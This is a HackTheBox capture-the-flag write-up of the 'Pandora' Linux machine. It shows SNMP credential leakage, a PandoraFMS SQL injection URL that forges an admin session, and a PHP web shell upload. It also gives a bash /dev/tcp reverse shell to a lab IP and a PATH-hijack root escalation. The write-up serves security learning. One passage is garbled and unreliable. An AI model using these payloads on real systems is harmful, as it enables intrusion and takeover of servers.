---
title: "Pandora HackTheBox Writeup: SNMP, SQL Injection and Session Hijacking"
description: >-
  Pandora HackTheBox Easy Linux machine writeup covering SNMP Fast Enumeration,
  Information Leakage, Local Port Forwarding, SQL Injection - Admin Session
  Hijacking, with practical enumeration, exploitat
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - pandora
  - snmp-fast-enumeration
  - information-leakage
  - local-port-forwarding
  - sql-injection-admin-session-hijacking
  - penetration-testing
  - privilege-escalation
---

# Pandora

{% embed url="https://app.hackthebox.com/machines/Pandora" %}

{% hint style="warning" %}
**Skills:**

* SNMP Fast Enumeration
* Information Leakage
* Local Port Forwarding
* SQL Injection - Admin Session Hijacking
* PandoraFMS v7.0NG Authenticated Remote Code Execution (CVE-2019-20224]
* Abusing Custom Binary - PATH Hijacking (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2555).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2556).png" alt="" width="563"><figcaption></figcaption></figure>

## TCP:

**Finding open TCP ports with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.136 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2557).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

<figure><img src="../../../.gitbook/assets/image (2533).png" alt="" width="563"><figcaption></figcaption></figure>

**TCP port version scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.136 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2534).png" alt=""><figcaption></figcaption></figure>

### Port 80:

We used `whatweb` to identify the technologies used by the web server:

<div align="right" data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2535).png" alt=""><figcaption></figcaption></figure></div>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (2536).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2537).png" alt=""><figcaption></figcaption></figure>

## UDP:

**Finding open UDP ports with Nmap:**

We also perform a scan on UDP ports with **Nmap**:

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.10.11.136 -oG allPortsUDP
```

we discover SNMP port 161, 17185, and 49201

<figure><img src="../../../.gitbook/assets/image (2538).png" alt=""><figcaption></figcaption></figure>

**UDP ports version scan with Nmap:**

Using Nmap to scan the version of UDP ports and extract the information into the "targeted" file:

```bash
nmap -sUCV -p 161,17185,49201 10.10.11.136 -oN targetedUDP
```

Discovery of sensitive information via SNMP, including a user:

* `daniel`
* Password: `HotelBabylon23`.

<figure><img src="../../../.gitbook/assets/image (2539).png" alt=""><figcaption></figcaption></figure>

## Port 161 - SNMP

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

**SNMP Enumeration**

To examine the exposed SNMP services, we used the following command

```bash
snmpbulkwalk -c public -v2c 10.10.11.136 > snmpcontent.txt
```

* By analyzing the content of `snmpcontent.txt`, we discovered sensitive information, including valid credentials:
  * **User**: `daniel`
  * **Password**: `HotelBabylon23`

<figure><img src="../../../.gitbook/assets/image (2540).png" alt=""><figcaption></figcaption></figure>

With the retrieved information, we established an SSH connection to the target machine:

```bash
ssh daniel@10.10.11.136
```

<figure><img src="../../../.gitbook/assets/image (2541).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

**Initial Search**

By exploring the directories accessible to user `daniel`, we identified interesting files and folders in the following path: `/var/www/pandora`

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2542).png" alt=""><figcaption></figcaption></figure></div>

This directory contains the PandoraFMS website, which does not appear to be accessible directly from the outside.

**Port Forwarding**

To access the PandoraFMS interface via our local machine, we configured an SSH tunnel:

```bash
ssh -L 80:127.0.0.1:80 daniel@10.10.11.136
```

## Exploitation Pandora FMS - SQL Injection

### **SQL Injection : Admin Session Hijacking**

This command redirects local HTTP requests to the internal web server.

<figure><img src="../../../.gitbook/assets/image (2543).png" alt=""><figcaption></figcaption></figure>

Version detected: **v7.0NG.742/\_FIX/\_PERL2020**.

<figure><img src="../../../.gitbook/assets/image (2544).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/shyam0904a/Pandora_v7.0NG.742_exploit_unauthenticated" %}

Known vulnerability in `chart_generator.php` through the `session_id` variable:

<figure><img src="../../../.gitbook/assets/image (2545).png" alt=""><figcaption></figcaption></figure>

```
http://127.0.0.1/pandora_console/include/chart_generator.php?session_id=1'
```

<figure><img src="../../../.gitbook/assets/image (2546).png" alt=""><figcaption></figcaption></figure>

Running SQL injection to spoof an administrator session:

<pre class="language-bash"><code class="lang-bash"><strong>http://127.0.0.1/pandora_console/include/chart_generator.php?session_id=%27%20union%20SELECT%201,2,%27id_usuario|s:5:%22admin%22;%27%20as%20data%20--%20SgGO
</strong></code></pre>

* This command returns an admin session cookie.

<figure><img src="../../../.gitbook/assets/image (2547).png" alt=""><figcaption></figcaption></figure>

Using the cookie to access the dashboard as administrator.

<figure><img src="../../../.gitbook/assets/image (2549).png" alt=""><figcaption></figcaption></figure>

### **Remote Code Execution (RCE) - (CVE-2019-20224]**

Navigate to **File Manager**.

<figure><img src="../../../.gitbook/assets/image (2551).png" alt=""><figcaption></figcaption></figure>

Uploading a malicious PHP file:

<pre class="language-php"><code class="lang-php"><strong>&#x3C;?php system($_GET['cmd']); ?>
</strong></code></pre>

* File accessible via `http://127.0.0.1/pandora_console/images/cmd.php`.

<figure><img src="../../../.gitbook/assets/image (2552).png" alt=""><figcaption></figcaption></figure>

Running a reverse shell:

* Local listening:

```bash
nc -nvlp 443
```

* Running the command on the target server:

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.26/443 0>%261"
```

Access gained as user `matt`.

<figure><img src="../../../.gitbook/assets/image (2553).png" alt=""><figcaption></figcaption></figure>

**Preparing the Terminal:**

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

Allows increased comfort of use in an interactive terminal.

### Flag User.txt :)

<figure><img src="../../../.gitbook/assets/image (2554).png" alt="" width="563"><figcaption></figcaption></figure>

## PATH Hijacking - Abusing Custom Binary

**Searching Binaries with SUID Permissions**

```bash
find / -perm -4000 2>/dev/null
```

Result: An interesting binary file was found:/ /\&#xNAN;**`/usr/bin/pandora_backup`**.

<figure><img src="../../../.gitbook/assets/image (974).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (975).png" alt=""><figcaption></figcaption></figure>

**Binary Analysis with `ltrace`**

To understand how the binary works, we used **`ltrace`** (a system call tracing tool) to observe the system calls made by this binary:

```bash
ltrace /usr/bin/pandora_backup
```

This allowed us to see that the binary was executing the **KEEP/**_**0/**_**/\_** command without using an absolute path to the executable, which creates a potential vulnerability. In other words, if we modify our **`PATH`** to include a directory containing a malicious executable called `tar`, this would be executed instead of the original.

<figure><img src="../../../.gitbook/assets/image (977).png" alt=""><figcaption></figcaption></figure>

**Exploitation via PATH Hijacking**

**Creating a malicious `tar` file:** We created a file named `tar` in the `/tmp/` directory with execution permissions **SUID**. This file contains a command to open a bash shell with elevated privileges:

```bash
chmod 4777 /bin/bash
```

**Modification of the `PATH` variable:** To force the system to use our malicious version of `tar`, we modified the `PATH` variable to prioritize the `/tmp/` directory

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../../.gitbook/assets/image (978).png" alt=""><figcaption></figcaption></figure>

**Executing the vulnerable binary:** After modifying the `PATH`, we executed the **`pandora_backup`** binary:

<figure><img src="../../../.gitbook/assets/image (979).png" alt=""><figcaption></figcaption></figure>

By running our modified version of `tar`, an elevated Bash shell was opened, giving us `root` access.

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (980).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (981).png" alt="" width="515"><figcaption></figcaption></figure>
